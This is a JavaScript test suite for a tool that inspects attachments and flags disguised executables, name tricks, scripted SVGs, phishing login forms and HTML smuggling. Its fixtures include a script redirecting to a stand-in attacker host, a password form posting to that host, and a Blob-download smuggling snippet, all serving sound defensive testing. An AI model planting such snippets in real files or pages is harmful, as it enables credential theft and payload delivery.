import test from 'node:test';
import assert from 'node:assert/strict';
import { inspectFile, sniff, sha256 } from '../assets/js/engine/files.js';

const bytes = (s) => Uint8Array.from(s, (c) => c.charCodeAt(0));
const look = async (name, data, type = '') => { const b = typeof data === 'string' ? bytes(data) : data; return (await inspectFile({ name, type, bytes: b, size: b.length })).flags.map((f) => f.id); };

test('trusts the contents, not the name', async () => {
  assert.equal(sniff(bytes('MZ\x90\x00')), 'exe');
  assert.equal(sniff(bytes('%PDF-1.7')), 'pdf');
  assert.ok((await look('fatura.pdf', 'MZ\x90\x00')).includes('att-mismatch'));
});

test('sees through file name tricks', async () => {
  assert.ok((await look('fatura.pdf.exe', 'MZ')).includes('att-double-ext'));
  assert.ok((await look('fatura\u202Efdp.exe', 'MZ')).includes('att-rtlo'));
  assert.ok((await look('Belge.lnk', 'L\0\0\0')).includes('att-lnk'));
});

test('recognises files that act like pages', async () => {
  assert.ok((await look('a.svg', '<svg xmlns="http://www.w3.org/2000/svg"><script>location="https://evil.top"</script></svg>')).includes('att-svg-script'));
  assert.ok((await look('a.html', '<form action="https://evil.top"><input type=password></form>')).includes('att-html-login'));
  assert.ok((await look('a.html', '<script>var b=new Blob([atob("AAAA")]);URL.createObjectURL(b);a.download="x.zip"</script>')).includes('att-html-smuggling'));
});

test('ordinary files stay ordinary', async () => {
  assert.deepEqual(await look('tatil.jpg', bytes('\xff\xd8\xff\xe0\0\x10JFIF')), []);
  assert.deepEqual(await look('not.txt', 'selam'), []);
  assert.deepEqual(await look('rapor.pdf', '%PDF-1.7\n1 0 obj<</Type/Catalog>>endobj'), []);
});

test('hashes with SHA-256', async () => {
  assert.equal(await sha256(bytes('abc')), 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad');
});
